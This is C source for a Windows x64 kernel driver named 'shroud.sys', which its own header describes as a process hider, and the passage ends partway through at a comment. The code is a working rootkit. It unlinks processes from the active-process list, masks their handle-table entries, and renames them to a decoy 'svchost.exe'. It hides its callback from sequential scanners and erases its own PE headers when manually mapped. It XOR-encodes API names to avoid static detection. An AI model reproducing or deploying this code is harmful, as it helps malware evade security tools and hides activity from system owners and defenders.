// language: C, file: shroud.c, output: shroud.sys, target: Windows 10/11 x64 (WDK, MSVC)
// Kernel process hider: runtime discovery of EPROCESS.ActiveProcessLinks and EPROCESS.ImageFileName,
// immediate DKOM unlink + self-link, CID handle-table entry masking (PsLookupProcessByProcessId fails),
// dynamically resolved process-notify registration with the callback slot relocated behind an empty
// array slot (sequential callback scanners stop at the hole), manual-map self concealment (own PE
// header page erased when the image is absent from PsLoadedModuleList, SCM loads left intact for
// PatchGuard), optional Ob handle stripping (off by default, ObFl-detectable), runtime-random pool tag,
// optional research IOCTL device.

// ExAllocatePool2 / POOL_FLAG_* need Windows 10 2004 or newer headers/DDI level.
#if !defined(NTDDI_VERSION) || (NTDDI_VERSION < 0x0A000008)
#undef NTDDI_VERSION
#define NTDDI_VERSION 0x0A000008
#endif

#include <ntifs.h>
#include <ntddk.h>
#include "config.h"
#include "ocean_ioctl.h"

// Linker-provided image base symbol (RVA 0); no hardcoded address or module list needed.
extern UCHAR __ImageBase;

#if !defined(_AMD64_) && !defined(_M_AMD64)
#error "shroud.sys targets x64 only: runtime EPROCESS layout discovery and handle-table walking assume 64-bit canonical addresses"
#endif

// ExInitializeWorkItem / ExQueueWorkItem are the only kernel work-item primitives that need no
// DEVICE_OBJECT. Newer WDK headers annotate them deprecated; suppress the call-site warning only.
#pragma warning(disable: 4996)

// The compiler lowers aggregate zeroing to memset. Define it in our own .text so the linker never pulls
// a runtime-library member (and its separate sections) into the driver image. optnone keeps the loop from
// being folded back into a self-call.
#if defined(__clang__) || defined(__GNUC__)
__attribute__((optnone))
#endif
void* __cdecl memset(void* Dst, int Val, size_t Size) {
    volatile unsigned char* p = (volatile unsigned char*)Dst;
    while (Size > 0) {
        *p++ = (unsigned char)Val;
        Size--;
    }
    return Dst;
}

#define SHROUD_POOL_TAG_FALLBACK       'DspT'
#define SHROUD_LINK_SCAN_FIRST         0x100UL
#define SHROUD_LINK_SCAN_LAST          0x800UL
#define SHROUD_MAX_CANDIDATE           16384UL
#define SHROUD_HANDLE_TABLE_PUSH_DEF   0x30UL   // _HANDLE_TABLE handle-entry contention pushlock (Win10/11)
#define SHROUD_IMAGE_OFFSET_MIN        0x100UL
#define SHROUD_IMAGE_OFFSET_MAX        0x1000UL

#if SHROUD_DEBUG_PRINT
#define VDBG(fmt, ...) DbgPrint("[shroud] " fmt "\n", __VA_ARGS__)
#define VDBG0(msg) DbgPrint("[shroud] " msg "\n")
#else
#define VDBG(fmt, ...) ((VOID)0)
#define VDBG0(msg) ((VOID)0)
#endif

// Exported ntoskrnl helpers that are missing from (or inconsistent across) WDK header sets.
// Resolved at load time with MmGetSystemRoutineAddress.
typedef PUCHAR (*SHROUD_GET_IMAGE_FILE_NAME)(PEPROCESS Process);
typedef NTSTATUS (*SHROUD_LOCATE_IMAGE_NAME)(PEPROCESS Process, PUNICODE_STRING* ImageFileName);
typedef VOID (*SHROUD_UNBLOCK_PUSH_LOCK)(PEX_PUSH_LOCK PushLock, PVOID WaitBlock);
typedef BOOLEAN (*SHROUD_EXIT_PROCESS_CALLED)(PEPROCESS Process);

typedef enum _SHROUD_WORK_MODE {
    ShroudWorkHide = 0,
    ShroudWorkCheckName = 1
} SHROUD_WORK_MODE;

typedef struct _SHROUD_WORK_ITEM {
    WORK_QUEUE_ITEM WorkItem;
    SHROUD_WORK_MODE Mode;
    PEPROCESS Process;      // referenced while non-NULL
    HANDLE ProcessId;
    ULONGLONG NameHash;
    ULONG RetryDelayMs;
} SHROUD_WORK_ITEM, *PSHROUD_WORK_ITEM;

// The driver's hidden-process record. g_hidden[] lives in the driver image, not in pool.
// Process carries an ObReferenceObject while InUse; CID fields hold the entry pointer and the
// exact Low/High values that were zeroed so exit/unhide can put the entry back.
typedef struct _SHROUD_HIDDEN_ENTRY {
    PEPROCESS Process;
    HANDLE ProcessId;
    ULONGLONG NameHash;
    PVOID CidEntry;
    LONGLONG CidLow;
    LONGLONG CidHigh;
    UCHAR SavedImageName[SHROUD_IMAGE_NAME_BYTES];
    BOOLEAN InUse;
    BOOLEAN CidMasked;
    BOOLEAN NameMasked;
} SHROUD_HIDDEN_ENTRY, *PSHROUD_HIDDEN_ENTRY;

static SHROUD_GET_IMAGE_FILE_NAME g_get_process_image_name = NULL;
static SHROUD_LOCATE_IMAGE_NAME g_locate_process_image_name = NULL;
static SHROUD_UNBLOCK_PUSH_LOCK g_unblock_push_lock = NULL;
static SHROUD_EXIT_PROCESS_CALLED g_exit_process_called = NULL;

static PVOID g_cid_table = NULL;                // PspCidTable (_HANDLE_TABLE*), resolved at runtime
static ULONG g_cid_push_offset = SHROUD_HANDLE_TABLE_PUSH_DEF;
static ULONG g_pool_tag = SHROUD_POOL_TAG_FALLBACK;
static KMUTEX g_ops_mutex;                      // serializes hide/unhide/exit lifecycle operations
static KSPIN_LOCK g_table_lock;                 // protects g_hidden[] and g_hidden_count
static SHROUD_HIDDEN_ENTRY g_hidden[SHROUD_MAX_HIDDEN];
static volatile LONG g_work_count = 0;
static volatile LONG g_unloading = 0;
static ULONG g_links_offset = 0;
static ULONG g_image_name_offset = 0;           // 0 = ImageFileName masking disabled
static ULONG g_hidden_count = 0;
static BOOLEAN g_notify_ex = FALSE;
static BOOLEAN g_notify_legacy = FALSE;
static NTSTATUS g_notify_status = 0;            // last registration status, reported through status IOCTL
static PVOID g_notify_array = NULL;             // PspCreateProcessNotifyRoutine, resolved at runtime
typedef NTSTATUS (*SHROUD_SET_PROC_NOTIFY)(PVOID NotifyRoutine, BOOLEAN Remove);
static SHROUD_SET_PROC_NOTIFY g_set_process_notify = NULL;      // resolved at runtime (no import)
static SHROUD_SET_PROC_NOTIFY g_set_process_notify_ex = NULL;   // resolved at runtime (no import)
static BOOLEAN g_handle_protect = FALSE;
static PVOID g_ob_handle = NULL;
#if SHROUD_PROTECT_HANDLES
static NTSTATUS g_ob_status = 0;
#endif
#if SHROUD_ALLOW_IOCTL
static PDEVICE_OBJECT g_device_object = NULL;
static IO_REMOVE_LOCK g_remove_lock;
#endif

static VOID ShroudWorkerRoutine(PVOID Context);

// ---------------------------------------------------------------------------
// Pointer, routine, and hash helpers
// ---------------------------------------------------------------------------

static BOOLEAN ShroudIsKernelPointer(ULONG_PTR Value) {
    // x64 canonical kernel half starts at 0xFFFF800000000000; list links are at least 8-byte aligned.
    return (BOOLEAN)((Value >= 0xFFFF800000000000ULL) && ((Value & 0x7) == 0));
}

static BOOLEAN ShroudIsListEntryReadable(PLIST_ENTRY Entry) {
    return (BOOLEAN)(ShroudIsKernelPointer((ULONG_PTR)Entry) &&
                     MmIsAddressValid(Entry) &&
                     MmIsAddressValid((PUCHAR)Entry + sizeof(LIST_ENTRY) - 1));
}

// Stack-decoded export lookup: the encoded bytes (XOR 0x5A, read through a volatile pointer so the
// compiler cannot constant-fold the decode) never appear in the image as names.
static PVOID ShroudResolveEncoded(const UCHAR* Encoded, ULONG Length) {
    WCHAR name[64];
    if (Encoded == NULL || Length == 0 || Length >= 64) return NULL;
    volatile const UCHAR* p = Encoded;
    for (ULONG i = 0; i < Length; i++) name[i] = (WCHAR)(p[i] ^ 0x5A);
    name[Length] = 0;
    UNICODE_STRING routine;
    RtlInitUnicodeString(&routine, name);
    PVOID address = MmGetSystemRoutineAddress(&routine);
    RtlZeroMemory(name, sizeof(name));
    return address;
}

// ---------------------------------------------------------------------------
// Notify-array concealment
//
// PsSetCreateProcessNotifyRoutine / -Ex / -Ex2 all store their EX_CALLBACK blocks in one 64-slot
// ntoskrnl array (PspCreateProcessNotifyRoutine). The kernel's dispatch and unregister loops scan
// every slot, skipping NULLs, but sequential scanners (Kdrill ccb) stop at the first NULL slot.
// Registrations are inserted at the lowest free slot, so the entry is moved to slot 63 behind an
// empty hole at the original index. The callback block itself is untouched; unregister still finds
// it by scanning the full array. Window between the two writes is a duplicate slot: both callbacks
// are idempotent (duplicate hide is rejected; duplicate exit restore finds no entry).
// ---------------------------------------------------------------------------
#define SHROUD_NOTIFY_SLOTS       64UL
#define SHROUD_NOTIFY_STEALTH_SLOT 63UL

// The registration wrapper name is decoded on the stack so the image carries no plaintext copy.
static PVOID ShroudResolveNotifySetter(BOOLEAN Ex) {
    static const UCHAR encoded[] = {
        0x0A, 0x29, 0x09, 0x3F, 0x2E, 0x19, 0x28, 0x3F, 0x3B, 0x2E, 0x3F,
        0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x14, 0x35, 0x2E, 0x33,
        0x3C, 0x23, 0x08, 0x35, 0x2F, 0x2E, 0x33, 0x34, 0x3F
    };
    WCHAR name[SHROUD_NOTIFY_SLOTS];
    ULONG length = 0;
    volatile const UCHAR* p = encoded;
    for (ULONG i = 0; i < sizeof(encoded); i++) {
        name[length++] = (WCHAR)(p[i] ^ 0x5A);
    }
    if (Ex) {
        name[length++] = L'E';
        name[length++] = L'x';
    }
    name[length] = 0;
    UNICODE_STRING routine;
    RtlInitUnicodeString(&routine, name);
    PVOID address = MmGetSystemRoutineAddress(&routine);
    RtlZeroMemory(name, sizeof(name));
    return address;
}

static BOOLEAN ShroudNotifyBlockMatches(PVOID SlotValue, PVOID CallbackFn) {
    ULONG_PTR block = ((ULONG_PTR)SlotValue) & ~(ULONG_PTR)0xF;   // low bits are registration flags
    if (!ShroudIsKernelPointer(block) || !MmIsAddressValid((PUCHAR)block + 8)) return FALSE;
    PVOID fn = NULL;
    RtlCopyMemory(&fn, (PUCHAR)block + 8, sizeof(fn));
    return (BOOLEAN)(fn == CallbackFn);
}

// Wrapper (PsSetCreateProcessNotifyRoutine[Ex]) has one rel32 call to the internal registrar; the
// registrar loads the 64-slot array with a RIP-relative LEA. Identify the array by finding the
// slot whose EX_CALLBACK block holds CallbackFn, so no hardcoded offsets or byte signatures.
static PVOID ShroudLocateNotifyArray(PVOID Wrapper, PVOID CallbackFn, PLONG OutSlot) {
    if (Wrapper == NULL || CallbackFn == NULL) return NULL;
    if (!ShroudIsKernelPointer((ULONG_PTR)Wrapper) || !MmIsAddressValid(Wrapper) ||
        !MmIsAddressValid((PUCHAR)Wrapper + 0x3F)) return NULL;

    PUCHAR wrapper = (PUCHAR)Wrapper;
    PUCHAR internal = NULL;
    for (ULONG i = 0; i + 5 <= 0x40; i++) {
        if (wrapper[i] != 0xE8) continue;
        LONG rel = 0;
        RtlCopyMemory(&rel, wrapper + i + 1, sizeof(rel));
        PUCHAR target = wrapper + i + 5 + rel;
        if (!ShroudIsKernelPointer((ULONG_PTR)target) || !MmIsAddressValid(target)) continue;
        internal = target;
        break;
    }
    if (internal == NULL || !MmIsAddressValid(internal) || !MmIsAddressValid(internal + 0x1FF)) return NULL;

    for (ULONG i = 0; i + 7 <= 0x200; i++) {
        UCHAR rex = internal[i];
        if ((rex != 0x48 && rex != 0x4C) || internal[i + 1] != 0x8D || (internal[i + 2] & 0xC7) != 0x05) continue;
        LONG disp = 0;
        RtlCopyMemory(&disp, internal + i + 3, sizeof(disp));
        PUCHAR candidate = internal + i + 7 + disp;
        if (!ShroudIsKernelPointer((ULONG_PTR)candidate)) continue;

        for (ULONG slot = 0; slot < SHROUD_NOTIFY_SLOTS; slot++) {
            PUCHAR field = candidate + slot * sizeof(PVOID);
            if (!MmIsAddressValid(field) || !MmIsAddressValid(field + sizeof(PVOID) - 1)) continue;
            PVOID value = NULL;
            RtlCopyMemory(&value, field, sizeof(value));
            if (value == NULL || !ShroudNotifyBlockMatches(value, CallbackFn)) continue;
            if (OutSlot != NULL) *OutSlot = (LONG)slot;
            return candidate;
        }
    }
    return NULL;
}

// The kernel's notify registrar rejects callbacks that do not live in a loaded image
// (STATUS_ACCESS_DENIED), so every manually mapped driver is refused. Register a harmless stub
// inside ntoskrnl to pass the loaded-image gate, then retarget the allocated callback block
// (function pointer at +8) to the real routine. Used only when the direct legacy call is denied.
static BOOLEAN ShroudRetargetNotifyBlock(PVOID Wrapper, PVOID StubFn, PVOID RealFn) {
    LONG slot = -1;
    PVOID array = ShroudLocateNotifyArray(Wrapper, StubFn, &slot);
    if (array == NULL || slot < 0) return FALSE;
    PUCHAR field = (PUCHAR)array + (ULONG)slot * sizeof(PVOID);
    if (!MmIsAddressValid(field) || !MmIsAddressValid(field + sizeof(PVOID) - 1)) return FALSE;
    PVOID value = NULL;
    RtlCopyMemory(&value, field, sizeof(value));
    ULONG_PTR block = ((ULONG_PTR)value) & ~(ULONG_PTR)0xF;
    if (!ShroudIsKernelPointer(block) || !MmIsAddressValid((PUCHAR)block + 0x0F)) return FALSE;
    InterlockedExchangePointer((PVOID volatile*)((PUCHAR)block + 8), RealFn);
    return TRUE;
}

// Write slot 63 first (temporary duplicate callbacks), then clear the original slot (hole).
static VOID ShroudConcealNotifySlot(PVOID Wrapper, PVOID CallbackFn) {
    LONG slot = -1;
    PVOID array = ShroudLocateNotifyArray(Wrapper, CallbackFn, &slot);
    if (array == NULL || slot < 0) return;
    g_notify_array = array;
    if ((ULONG)slot >= SHROUD_NOTIFY_STEALTH_SLOT) return;

    PUCHAR original = (PUCHAR)array + (ULONG)slot * sizeof(PVOID);
    PUCHAR last = (PUCHAR)array + SHROUD_NOTIFY_STEALTH_SLOT * sizeof(PVOID);
    PVOID occupant = NULL;
    RtlCopyMemory(&occupant, last, sizeof(occupant));
    if (occupant != NULL) return;                 // array nearly full; leave layout untouched

    PVOID value = NULL;
    RtlCopyMemory(&value, original, sizeof(value));
    InterlockedExchangePointer((PVOID volatile*)last, value);
    MemoryBarrier();
    InterlockedExchangePointer((PVOID volatile*)original, NULL);
}

// Fallback only: clears any leftover slot for CallbackFn if API unregistration did not remove it.
static VOID ShroudClearNotifySlot(PVOID Array, PVOID CallbackFn) {
    if (Array == NULL || CallbackFn == NULL || !ShroudIsKernelPointer((ULONG_PTR)Array)) return;
    for (ULONG slot = 0; slot < SHROUD_NOTIFY_SLOTS; slot++) {
        PUCHAR field = (PUCHAR)Array + slot * sizeof(PVOID);
        if (!MmIsAddressValid(field) || !MmIsAddressValid(field + sizeof(PVOID) - 1)) return;
        PVOID value = NULL;
        RtlCopyMemory(&value, field, sizeof(value));
        if (value != NULL && ShroudNotifyBlockMatches(value, CallbackFn)) {
            InterlockedExchangePointer((PVOID volatile*)field, NULL);
        }
    }
}

// ---------------------------------------------------------------------------
// Manual-map / load-path self concealment
//
// A driver loaded through MmLoadSystemImage (SCM) sits in PsLoadedModuleList, which PatchGuard
// protects (BugCheck 0x109, type 0x19, "loaded module list modification"); unlinking it is a
// guaranteed delayed bugcheck, and its image headers are read-only mapped. A manually mapped
// driver has no PsLoadedModuleList entry, no \Driver object and no service/file trace, and its
// image lives in writable pool: when we detect our image is absent from the loaded-module list we
// erase the first page (MZ/PE headers, section-name strings) so kernel PE scanners skip the image
// entirely, like a headerless private mapping.
// ---------------------------------------------------------------------------
typedef struct _SHROUD_LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;       // +0x00
    LIST_ENTRY InMemoryOrderLinks;     // +0x10
    LIST_ENTRY InInitializationOrderLinks; // +0x20
    PVOID DllBase;                     // +0x30 (stable x64 layout, Windows 10/11)
    PVOID EntryPoint;                  // +0x38
    ULONG SizeOfImage;                 // +0x40
} SHROUD_LDR_ENTRY, *PSHROUD_LDR_ENTRY;

#if SHROUD_ERASE_HEADERS
// Returns TRUE unless it proves the image is absent from PsLoadedModuleList (conservative on any
// unreadable/invalid structure so a transient condition never erases headers of a listed image).
static BOOLEAN ShroudImageMayBeListed(PUCHAR Base) {
    static const UCHAR encoded[] = {
        0x0A, 0x29, 0x16, 0x35, 0x3B, 0x3E, 0x3F, 0x3E, 0x17, 0x35, 0x3E, 0x2F,
        0x36, 0x3F, 0x16, 0x33, 0x29, 0x2E
    };
    PLIST_ENTRY head = (PLIST_ENTRY)ShroudResolveEncoded(encoded, sizeof(encoded));
    if (head == NULL || !ShroudIsKernelPointer((ULONG_PTR)head) || !MmIsAddressValid(head) ||
        !MmIsAddressValid((PUCHAR)head + sizeof(LIST_ENTRY) - 1)) return TRUE;

    PLIST_ENTRY link = head->Flink;
    for (ULONG i = 0; i < 4096; i++) {
        if (link == head) return FALSE;               // full ring walked, image not listed
        if (!ShroudIsListEntryReadable(link) || !MmIsAddressValid((PUCHAR)link + sizeof(SHROUD_LDR_ENTRY) - 1)) return TRUE;
        PSHROUD_LDR_ENTRY entry = (PSHROUD_LDR_ENTRY)link;
        if (entry->DllBase == Base) return TRUE;
        PLIST_ENTRY next = entry->InLoadOrderLinks.Flink;
        if (next == link) return TRUE;
        link = next;
    }
    return TRUE;
}

static VOID ShroudEraseOwnHeaders(VOID) {
    PUCHAR base = (PUCHAR)&__ImageBase;
    if (!ShroudIsKernelPointer((ULONG_PTR)base) || !MmIsAddressValid(base) ||
        !MmIsAddressValid(base + 0xFFF)) return;
    if (base[0] != 'M' || base[1] != 'Z') return;    // header already absent or erased
    if (ShroudImageMayBeListed(base)) return;        // SCM-loaded: PatchGuard-protected list/image, leave intact
    if ((ULONG_PTR)((PUCHAR)&ShroudEraseOwnHeaders - base) < 0x1000) return;   // never zero the executing page

    volatile UCHAR* page = (volatile UCHAR*)base;
    for (ULONG i = 0; i < 0x1000; i++) page[i] = 0;
}
#endif

// FNV-1a 64 over the basename (text after the last '\' or '/'), ASCII only, lowercased, full length.
static ULONGLONG ShroudHashUnicodeBase(PCUNICODE_STRING Name) {
    if (Name == NULL || Name->Buffer == NULL || (ULONG)Name->Length < (ULONG)sizeof(WCHAR)) return 0;
    ULONG chars = (ULONG)Name->Length / (ULONG)sizeof(WCHAR);
    ULONG start = 0;
    for (ULONG i = 0; i < chars; i++) {
        WCHAR c = Name->Buffer[i];
        if (c == L'\\' || c == L'/') start = i + 1;
    }
    if (start >= chars) return 0;
    ULONGLONG hash = SHROUD_FNV_OFFSET_BASIS;
    ULONG consumed = 0;
    for (ULONG i = start; i < chars; i++) {
        WCHAR c = Name->Buffer[i];
        if (c == 0) break;
        if (c > 0x7F) return 0;
        if (c >= L'A' && c <= L'Z') c = (WCHAR)(c + (L'a' - L'A'));
        hash ^= (ULONGLONG)c;
        hash *= SHROUD_FNV_PRIME;
        consumed++;
    }
    return (consumed != 0) ? hash : 0;
}

// Fallback over the 15-byte EPROCESS.ImageFileName field when the full path cannot be queried.
static ULONGLONG ShroudHashImageField(const UCHAR* Name) {
    if (Name == NULL) return 0;
    ULONGLONG hash = SHROUD_FNV_OFFSET_BASIS;
    ULONG consumed = 0;
    for (ULONG i = 0; i < SHROUD_IMAGE_NAME_BYTES; i++) {
        UCHAR c = Name[i];
        if (c == 0) break;
        if (c >= 0x80) return 0;
        if (c >= 'A' && c <= 'Z') c = (UCHAR)(c + ('a' - 'A'));
        hash ^= (ULONGLONG)c;
        hash *= SHROUD_FNV_PRIME;
        consumed++;
    }
    return (consumed != 0) ? hash : 0;
}

// PASSIVE_LEVEL: SeLocateProcessImageName allocates its output buffer from nonpaged pool.
static ULONGLONG ShroudHashProcess(PEPROCESS Process) {
    if (Process == NULL) return 0;
    if (g_locate_process_image_name != NULL) {
        PUNICODE_STRING image = NULL;
        if (NT_SUCCESS(g_locate_process_image_name(Process, &image)) && image != NULL) {
            ULONGLONG hash = ShroudHashUnicodeBase(image);
            ExFreePool(image);
            if (hash != 0) return hash;
        }
    }
    if (g_get_process_image_name != NULL) {
        return ShroudHashImageField(g_get_process_image_name(Process));
    }
    return 0;
}

// ---------------------------------------------------------------------------
// Runtime discovery of EPROCESS.ActiveProcessLinks (PASSIVE_LEVEL)
// ---------------------------------------------------------------------------

static BOOLEAN ShroudPidPlausible(ULONG_PTR Pid) {
    // Real process IDs are 4-byte multiples in [4, 0xFFFFFFF0]. A kernel pointer or an arbitrary
    // structure field read at a wrong candidate offset falls outside this range.
    return (BOOLEAN)(Pid >= 4 && Pid <= 0xFFFFFFF0UL && (Pid & 3) == 0);
}

static BOOLEAN ShroudWalkCandidate(ULONG Offset, PEPROCESS SystemProcess, PEPROCESS CurrentProcess,
                                   ULONG* OutLength, BOOLEAN* OutHasCurrent) {
    PLIST_ENTRY system_node = (PLIST_ENTRY)((PUCHAR)SystemProcess + Offset);
    PLIST_ENTRY current_node = (PLIST_ENTRY)((PUCHAR)CurrentProcess + Offset);
    if (!ShroudIsListEntryReadable(system_node)) return FALSE;

    PLIST_ENTRY sys_flink = system_node->Flink;
    PLIST_ENTRY sys_blink = system_node->Blink;
    if (!ShroudIsKernelPointer((ULONG_PTR)sys_flink) || !ShroudIsKernelPointer((ULONG_PTR)sys_blink)) return FALSE;
    if (sys_flink == system_node || sys_blink == system_node) return FALSE;  // fewer than two entries

    const ULONG_PTR current_pid = (ULONG_PTR)PsGetCurrentProcessId();
    BOOLEAN has_current = (BOOLEAN)(CurrentProcess == SystemProcess);
    PLIST_ENTRY node = sys_flink;
    ULONG count = 0;
    BOOLEAN closed = FALSE;

    while (count < SHROUD_MAX_CANDIDATE) {
        if (node == system_node) break;
        if (!ShroudIsListEntryReadable(node)) break;

        PLIST_ENTRY flink = node->Flink;
        PLIST_ENTRY blink = node->Blink;
        if (!ShroudIsKernelPointer((ULONG_PTR)flink) || !ShroudIsKernelPointer((ULONG_PTR)blink)) break;
        if (flink == node || blink == node) break;

        // Back link must point at this node, and the first node's Blink must be the System node.
        if (blink == system_node) {
            if (sys_flink != node) break;
        } else {
            if (!ShroudIsListEntryReadable(blink)) break;
            if (blink->Flink != node) break;
        }

        // Every node before the closing one must sit at Offset inside a real EPROCESS, proven by a
        // plausible PID at node - Offset and by that PID sitting immediately before the node.
        // ActiveProcessLinks directly follows UniqueProcessId in EPROCESS on every supported build.
        // Other process-spanning lists that would otherwise pass the walk and ring checks
        // (KPROCESS.ProcessListEntry, EPROCESS.MmProcessLinks) fail the adjacency test, so the scan
        // locks onto the list process enumeration actually walks (confirmed live on 26100: only
        // ActiveProcessLinks hides from NtQuerySystemInformation; the other two do not).
        // The closing node is exempt: when PsActiveProcessHead is a standalone list head it is the
        // last node visited before the ring returns to the System node, and is not an EPROCESS.
        if (flink != system_node) {
            PEPROCESS candidate = (PEPROCESS)((PUCHAR)node - Offset);
            if (!ShroudIsKernelPointer((ULONG_PTR)candidate) || !MmIsAddressValid(candidate)) break;
            ULONG_PTR pid = (ULONG_PTR)PsGetProcessId(candidate);
            if (!ShroudPidPlausible(pid)) break;
            if (pid != *(volatile ULONG_PTR*)((PUCHAR)node - sizeof(ULONG_PTR))) break;
            if (node == current_node) {
                if (pid != current_pid) break;
                has_current = TRUE;
            }
        } else if (node == current_node) {
            has_current = TRUE;
        }

        count++;
        if (flink == system_node) {
            if (sys_blink != node) break;   // last node's Flink closes the ring only if System.Blink is that node
            closed = TRUE;
            break;
        }
        node = flink;
    }

    if (!closed || count < 2UL) return FALSE;
    *OutLength = count;
    *OutHasCurrent = has_current;
    return TRUE;
}

static ULONG ShroudDiscoverLinksOffset(VOID) {
    PEPROCESS system_process = PsInitialSystemProcess;
    PEPROCESS current_process = PsGetCurrentProcess();
    if (!ShroudIsKernelPointer((ULONG_PTR)system_process) || !ShroudIsKernelPointer((ULONG_PTR)current_process)) return 0;

    ULONG best_offset = 0;
    ULONG best_length = 0;
    BOOLEAN best_has_current = FALSE;

    for (ULONG offset = SHROUD_LINK_SCAN_FIRST; offset <= SHROUD_LINK_SCAN_LAST; offset += (ULONG)sizeof(PVOID)) {
        if (!MmIsAddressValid((PUCHAR)system_process + offset)) continue;
        ULONG length = 0;
        BOOLEAN has_current = FALSE;
        if (!ShroudWalkCandidate(offset, system_process, current_process, &length, &has_current)) continue;

        BOOLEAN better = FALSE;
        if (best_offset == 0) better = TRUE;
        else if (has_current != best_has_current) better = has_current;
        else if (length > best_length) better = TRUE;
        if (better) {
            best_offset = offset;
            best_length = length;
            best_has_current = has_current;
        }
    }
    if (best_offset != 0) {
        VDBG("links offset 0x%lX (%lu nodes, current=%lu)", best_offset, best_length, (ULONG)best_has_current);
    }
    return best_offset;
}

// EPROCESS.ImageFileName offset = pointer returned by PsGetProcessImageFileName(System) - System EPROCESS.
static ULONG ShroudDiscoverImageNameOffset(VOID) {
    PEPROCESS system_process = PsInitialSystemProcess;
    if (!ShroudIsKernelPointer((ULONG_PTR)system_process) || g_get_process_image_name == NULL) return 0;
    PUCHAR name = g_get_process_image_name(system_process);
    if (!ShroudIsKernelPointer((ULONG_PTR)name) || name <= (PUCHAR)system_process) return 0;
    ULONG_PTR offset = (ULONG_PTR)(name - (PUCHAR)system_process);
    if (offset < SHROUD_IMAGE_OFFSET_MIN || offset > SHROUD_IMAGE_OFFSET_MAX) return 0;
    if (!MmIsAddressValid((PUCHAR)system_process + offset + SHROUD_IMAGE_NAME_BYTES - 1)) return 0;
    if (name[0] < 0x20 || name[0] > 0x7E) return 0;   // sanity: looks like a printable image name
    VDBG("ImageFileName offset 0x%lX", (ULONG)offset);
    return (ULONG)offset;
}

static VOID ShroudMaskImageName(PEPROCESS Process, UCHAR* Saved) {
    static const UCHAR encoded[SHROUD_IMAGE_NAME_BYTES] = {
        0x29, 0x2C, 0x39, 0x32, 0x35, 0x29, 0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x5A, 0x5A, 0x5A
    };
    if (g_image_name_offset == 0 || Process == NULL || Saved == NULL) return;
    UCHAR decoy[SHROUD_IMAGE_NAME_BYTES];
    volatile const UCHAR* p = encoded;
    for (ULONG i = 0; i < SHROUD_IMAGE_NAME_BYTES; i++) decoy[i] = (UCHAR)(p[i] ^ 0x5A);
    PUCHAR field = (PUCHAR)Process + g_image_name_offset;
    RtlCopyMemory(Saved, field, SHROUD_IMAGE_NAME_BYTES);
    RtlCopyMemory(field, decoy, SHROUD_IMAGE_NAME_BYTES);
    RtlZeroMemory(decoy, sizeof(decoy));
}

static VOID ShroudRestoreImageName(PEPROCESS Process, const UCHAR* Saved) {
    if (g_image_name_offset == 0 || Process == NULL || Saved == NULL) return;
    RtlCopyMemory((PUCHAR)Process + g_image_name_offset, Saved, SHROUD_IMAGE_NAME_BYTES);
}

// ---------------------------------------------------------------------------
// CID handle-table entry masking
//
// PspReferenceCidTableEntry walks PspCidTable and returns NULL when the slot's LowValue is 0
// (ExLockHandleTableEntry returns FALSE for a zero entry), so PsLookupProcessByProcessId and
// OpenProcess-by-PID fail cleanly. The slot is NOT freed and never enters the free list: it stays
// allocated and is restored on unhide/exit. PspProcessDelete later expects the CID slot to be
// valid (ExMapHandleToPointer != NULL), so exit notification must restore the entry first.
// ---------------------------------------------------------------------------

static PEPROCESS ShroudCidEntryObject(LONGLONG Low) {
    // ExGetHandlePointer: sar rax,0x10; and rax,~0xF (object pointer occupies bits 16..63).
    ULONG_PTR raw = (ULONG_PTR)(((ULONGLONG)Low) >> 16);
    if (Low < 0) raw |= (ULONG_PTR)0xFFFF000000000000ULL;
    raw &= ~(ULONG_PTR)0xF;
    return (PEPROCESS)raw;
}

// Mirrors ExpLookupHandleTableEntry for levels 0/1/2. Table = _HANDLE_TABLE base.
static PVOID ShroudCidLookupEntry(PVOID Table, ULONG_PTR Handle) {
    if (Table == NULL) return NULL;
    ULONG_PTR index = Handle & ~(ULONG_PTR)3;
    ULONG limit = *(volatile ULONG*)Table;
    if (index >= (ULONG_PTR)limit) return NULL;
    ULONG_PTR code = *(volatile ULONG_PTR*)((PUCHAR)Table + sizeof(ULONG_PTR));
    ULONG level = (ULONG)(code & 3);
    PUCHAR base = (PUCHAR)(code & ~(ULONG_PTR)3);
    if (!ShroudIsKernelPointer((ULONG_PTR)base) || !MmIsAddressValid(base)) return NULL;

    if (level == 0) {
        return base + index * 4;
    }
    if (level == 1) {
        PUCHAR midslot = base + (index >> 10) * 8;
        if (!ShroudIsKernelPointer((ULONG_PTR)midslot) || !MmIsAddressValid(midslot)) return NULL;
        ULONG_PTR leaf = *(volatile ULONG_PTR*)midslot;
        if (!ShroudIsKernelPointer(leaf) || !MmIsAddressValid((PUCHAR)leaf)) return NULL;
        return (PUCHAR)leaf + (index & 0x3FF) * 4;
    }
    if (level == 2) {
        PUCHAR highslot = base + (index >> 19) * 8;
        if (!ShroudIsKernelPointer((ULONG_PTR)highslot) || !MmIsAddressValid(highslot)) return NULL;
        ULONG_PTR mid = *(volatile ULONG_PTR*)highslot;
        if (!ShroudIsKernelPointer(mid) || !MmIsAddressValid((PUCHAR)mid)) return NULL;
        PUCHAR midslot = (PUCHAR)mid + ((index >> 10) & 0x1FF) * 8;
        if (!ShroudIsKernelPointer((ULONG_PTR)midslot) || !MmIsAddressValid(midslot)) return NULL;
        ULONG_PTR leaf = *(volatile ULONG_PTR*)midslot;
        if (!ShroudIsKernelPointer(leaf) || !MmIsAddressValid((PUCHAR)leaf)) return NULL;
        return (PUCHAR)leaf + (index & 0x3FF) * 4;
    }
    return NULL;
}

static BOOLEAN ShroudValidateCidTable(PVOID Table) {
    if (!ShroudIsKernelPointer((ULONG_PTR)Table)) return FALSE;
    if (!MmIsAddressValid(Table) || !MmIsAddressValid((PUCHAR)Table + 0x38)) return FALSE;
    ULONG limit = *(volatile ULONG*)Table;
    if (limit < 16 || limit > 0x10000000UL) return FALSE;

    // Strong validation: the current process's own PID entry must resolve to the current EPROCESS.
    PEPROCESS current = PsGetCurrentProcess();
    HANDLE pid = PsGetCurrentProcessId();
    PVOID entry = ShroudCidLookupEntry(Table, (ULONG_PTR)pid);
    if (entry == NULL || !MmIsAddressValid(entry) || !MmIsAddressValid((PUCHAR)entry + 15)) return FALSE;
    LONGLONG low = *(volatile LONGLONG*)entry;
    if ((low & 1) == 0) return FALSE;      // entry should be unlocked (bit0 = 1)
    return (BOOLEAN)(ShroudCidEntryObject(low) == current);
}

// Find the handle-table contention pushlock displacement from the `add rcx, imm8` feeding the
// ExfUnblockPushLock call inside the function that loaded PspCidTable.
